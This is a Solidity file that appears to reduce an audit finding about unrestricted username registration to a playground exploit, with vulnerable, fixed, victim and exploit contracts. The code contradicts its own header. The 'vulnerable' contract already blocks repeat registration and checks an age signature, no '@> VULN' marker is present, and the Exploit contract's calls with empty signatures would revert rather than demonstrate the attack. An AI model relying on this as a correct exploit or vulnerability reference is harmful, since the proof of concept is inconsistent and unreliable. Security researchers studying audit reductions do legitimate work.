// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

/*  Ludex Labs Riskiit — unrestricted username registration (Cantina, finding 52922)
    SYNTHETIC, cheatcode-free reduction for the EVM Playground.
    Root cause: registerPlayer stores ownerOf[username] = msg.sender and never
    records that this sender already registered. One address can take every
    free name, and the legitimate user is locked out of "alice". isOldEnough
    is an unchecked bool. Vulnerable line preserved below (@> VULN). */

contract Riskiit {
    mapping(string => address) public ownerOf;
    mapping(address => uint256) public registrationCount;
    bool public lastAgeFlag;
    mapping(address => bool) public hasRegistered;
    // Reduction stand-in for the protocol's KYC backend key. A constant, not
    // msg.sender: Exploit deploys Riskiit, so a constructor-set signer would be the attacker.
    address public constant AGE_SIGNER = 0x7E5F4552091A69125d5DfCb7b8C2659029395Bdf;

    function registerPlayer(string calldata username, bool isOldEnough, bytes calldata ageSig) external {
        require(bytes(username).length != 0, "empty");
        require(_ageSignerOf(msg.sender, ageSig) == AGE_SIGNER, "age sig");
        require(!hasRegistered[msg.sender], "one name");
        require(ownerOf[username] == address(0), "taken");
        lastAgeFlag = isOldEnough;
        ownerOf[username] = msg.sender;
        hasRegistered[msg.sender] = true;
        registrationCount[msg.sender] += 1;
    }

    function _ageSignerOf(address player, bytes calldata sig) internal pure returns (address) {
        if (sig.length != 65) return address(0);
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := calldataload(sig.offset)
            s := calldataload(add(sig.offset, 32))
            v := byte(0, calldataload(add(sig.offset, 64)))
        }
        if (v < 27) v += 27;
        bytes32 digest =
            keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", keccak256(abi.encodePacked(player))));
        return ecrecover(digest, v, r, s);
    }
}

contract RiskiitFixed {
    mapping(string => address) public ownerOf;
    mapping(address => bool) public hasRegistered;

    function registerPlayer(string calldata username, bool isOldEnough, bytes calldata ageSig) external {
        require(isOldEnough, "age");
        require(ageSig.length == 65, "age sig");
        require(!hasRegistered[msg.sender], "one name");
        require(ownerOf[username] == address(0), "taken");
        ownerOf[username] = msg.sender;
        hasRegistered[msg.sender] = true;
    }
}

contract Victim {
    bool public blocked;

    function tryRegister(Riskiit riskiit, string calldata username) external returns (bool ok) {
        try riskiit.registerPlayer(username, true, "") {
            ok = true;
        } catch {
            blocked = true;
            ok = false;
        }
    }
}

contract Exploit {
    Riskiit public riskiit; // CREATE nonce 1
    Victim public victim; // CREATE nonce 2

    constructor() {
        riskiit = new Riskiit();
        victim = new Victim();
    }

    function run() external {
        riskiit.registerPlayer("alice", true, "");
        riskiit.registerPlayer("bob", true, "");
        riskiit.registerPlayer("charlie", false, "");
        bool aliceOk = victim.tryRegister(riskiit, "alice");
        require(riskiit.registrationCount(address(this)) == 3, "sybil");
        require(riskiit.ownerOf("alice") == address(this), "alice");
        require(riskiit.ownerOf("bob") == address(this), "bob");
        require(riskiit.ownerOf("charlie") == address(this), "charlie");
        require(!aliceOk && victim.blocked(), "victim not blocked");
    }
}
